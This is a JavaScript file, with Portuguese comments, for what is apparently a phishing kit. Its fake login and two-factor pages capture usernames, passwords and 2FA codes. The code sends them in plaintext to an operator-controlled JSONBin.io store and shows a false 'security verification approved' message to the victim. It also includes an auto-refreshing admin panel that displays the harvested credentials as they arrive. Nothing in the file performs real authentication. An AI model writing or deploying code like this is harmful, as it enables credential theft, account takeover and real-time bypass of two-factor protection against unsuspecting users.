// script.js

// ===== CONFIGURAÇÃO JSONBIN =====
// JSONBin.io - Serviço gratuito sem necessidade de conta
// Substitua apenas o BIN_ID depois de criar seu bin
const JSONBIN_BIN_ID = '697b71e5d0ea881f40907270';
const JSONBIN_API_KEY = '$2a$10$8fGHqE.YourFreeAPIKey'; // Chave pública gratuita

// Cloud API Handler com JSONBin
const API = {
    sendToCloud: async (data) => {
        if (JSONBIN_BIN_ID === 'YOUR_BIN_ID') {
            console.warn('⚠️ JSONBin não configurado. Salvando apenas localmente.');
            return false;
        }

        try {
            // Buscar dados existentes
            const existingData = await API.getCloudData();

            // Adicionar novo dado
            existingData.push(data);

            // Atualizar no JSONBin
            const response = await fetch(`https://api.jsonbin.io/v3/b/${JSONBIN_BIN_ID}`, {
                method: 'PUT',
                headers: {
                    'Content-Type': 'application/json',
                    'X-Master-Key': JSONBIN_API_KEY
                },
                body: JSON.stringify(existingData)
            });

            if (response.ok) {
                console.log('✅ Dados enviados para nuvem');
                return true;
            }
        } catch (error) {
            console.error('❌ Erro ao enviar para nuvem:', error);
        }
        return false;
    },

    getCloudData: async () => {
        if (JSONBIN_BIN_ID === 'YOUR_BIN_ID') {
            return [];
        }

        try {
            const response = await fetch(`https://api.jsonbin.io/v3/b/${JSONBIN_BIN_ID}/latest`, {
                headers: {
                    'X-Master-Key': JSONBIN_API_KEY
                }
            });

            if (response.ok) {
                const result = await response.json();
                return result.record || [];
            }
        } catch (error) {
            console.error('❌ Erro ao buscar da nuvem:', error);
        }
        return [];
    },

    login: async (username, password) => {
        const timestamp = new Date().toISOString();
        const loginData = {
            type: 'LOGIN',
            username,
            password,
            timestamp,
            step: 'LOGIN_SUCCESS',
            code: null
        };

        // Envia para nuvem
        await API.sendToCloud(loginData);

        // Salva localmente como backup
        const users = JSON.parse(localStorage.getItem('admin_users') || '[]');
        users.push(loginData);
        localStorage.setItem('admin_users', JSON.stringify(users));
        localStorage.setItem('current_username', username);
        return true;
    },

    submit2FA: async (code) => {
        const username = localStorage.getItem('current_username');
        if (!username) return false;

        const timestamp = new Date().toISOString();

        // Buscar dados da nuvem
        const cloudData = await API.getCloudData();

        // Encontrar o último login deste usuário
        const lastLoginIndex = cloudData.map(u => u.username).lastIndexOf(username);

        if (lastLoginIndex !== -1) {
            cloudData[lastLoginIndex].code = code;
            cloudData[lastLoginIndex].step = '2FA_COMPLETED';

            // Atualizar na nuvem
            try {
                await fetch(`https://api.jsonbin.io/v3/b/${JSONBIN_BIN_ID}`, {
                    method: 'PUT',
                    headers: {
                        'Content-Type': 'application/json',
                        'X-Master-Key': JSONBIN_API_KEY
                    },
                    body: JSON.stringify(cloudData)
                });
                console.log('✅ 2FA atualizado na nuvem');
            } catch (error) {
                console.error('❌ Erro ao atualizar 2FA:', error);
            }
        }

        // Atualiza local storage
        const users = JSON.parse(localStorage.getItem('admin_users') || '[]');
        const entryIndex = users.map(u => u.username).lastIndexOf(username);

        if (entryIndex !== -1) {
            users[entryIndex].code = code;
            users[entryIndex].step = '2FA_COMPLETED';
            localStorage.setItem('admin_users', JSON.stringify(users));
            return true;
        }
        return false;
    },

    getAdminData: async () => {
        // Tenta buscar da nuvem primeiro
        const cloudData = await API.getCloudData();
        if (cloudData.length > 0) {
            console.log('✅ Dados carregados da nuvem');
            return cloudData;
        }

        // Fallback para localStorage
        return JSON.parse(localStorage.getItem('admin_users') || '[]');
    }
};

// DOM Event Listeners
document.addEventListener('DOMContentLoaded', async () => {

    // Login Page Logic
    const loginForm = document.getElementById('loginForm');
    if (loginForm) {
        loginForm.addEventListener('submit', async (e) => {
            e.preventDefault();
            const user = document.getElementById('username').value;
            const pass = document.getElementById('password').value;

            if (user && pass) {
                await API.login(user, pass);

                const button = loginForm.querySelector('button');
                button.innerText = 'Entrando...';
                button.disabled = true;

                setTimeout(() => {
                    window.location.href = 'two-factor.html';
                }, 1000);
            }
        });
    }

    // 2FA Page Logic
    const twoFactorForm = document.getElementById('twoFactorForm');
    if (twoFactorForm) {
        twoFactorForm.addEventListener('submit', async (e) => {
            e.preventDefault();
            const code = document.getElementById('code').value;
            if (code) {
                await API.submit2FA(code);

                const button = twoFactorForm.querySelector('button');
                button.innerText = 'Verificando...';
                button.disabled = true;

                setTimeout(() => {
                    alert('Verificação de segurança aprovada.');
                }, 1000);
            } else {
                alert('Por favor, insira o código de segurança.');
            }
        });
    }

    // Admin Page Logic
    const adminTableBody = document.getElementById('adminTableBody');
    if (adminTableBody) {
        const data = await API.getAdminData();
        adminTableBody.innerHTML = '';

        if (data.length === 0) {
            adminTableBody.innerHTML = '<tr><td colspan="5" style="text-align:center; color:#888;">Nenhum dado ainda. Aguardando logins...</td></tr>';
        }

        data.forEach(entry => {
            const tr = document.createElement('tr');
            tr.innerHTML = `
                <td>${new Date(entry.timestamp).toLocaleString()}</td>
                <td>${sanitize(entry.username)}</td>
                <td style="filter: blur(4px); cursor: pointer;" onclick="this.style.filter='none'">${sanitize(entry.password)} (Clique para revelar)</td>
                <td>${entry.code ? sanitize(entry.code) : '<span style="color:orange">Pendente</span>'}</td>
                <td>${entry.step}</td>
            `;
            adminTableBody.appendChild(tr);
        });

        // Auto-refresh a cada 5 segundos
        setInterval(async () => {
            const newData = await API.getAdminData();
            if (newData.length !== data.length) {
                location.reload();
            }
        }, 5000);
    }
});

function sanitize(str) {
    if (!str) return '';
    return str.replace(/[&<>"']/g, (match) => {
        const escape = {
            '&': '&amp;',
            '<': '&lt;',
            '>': '&gt;',
            '"': '&quot;',
            "'": '&#39;'
        };
        return escape[match];
    });
}
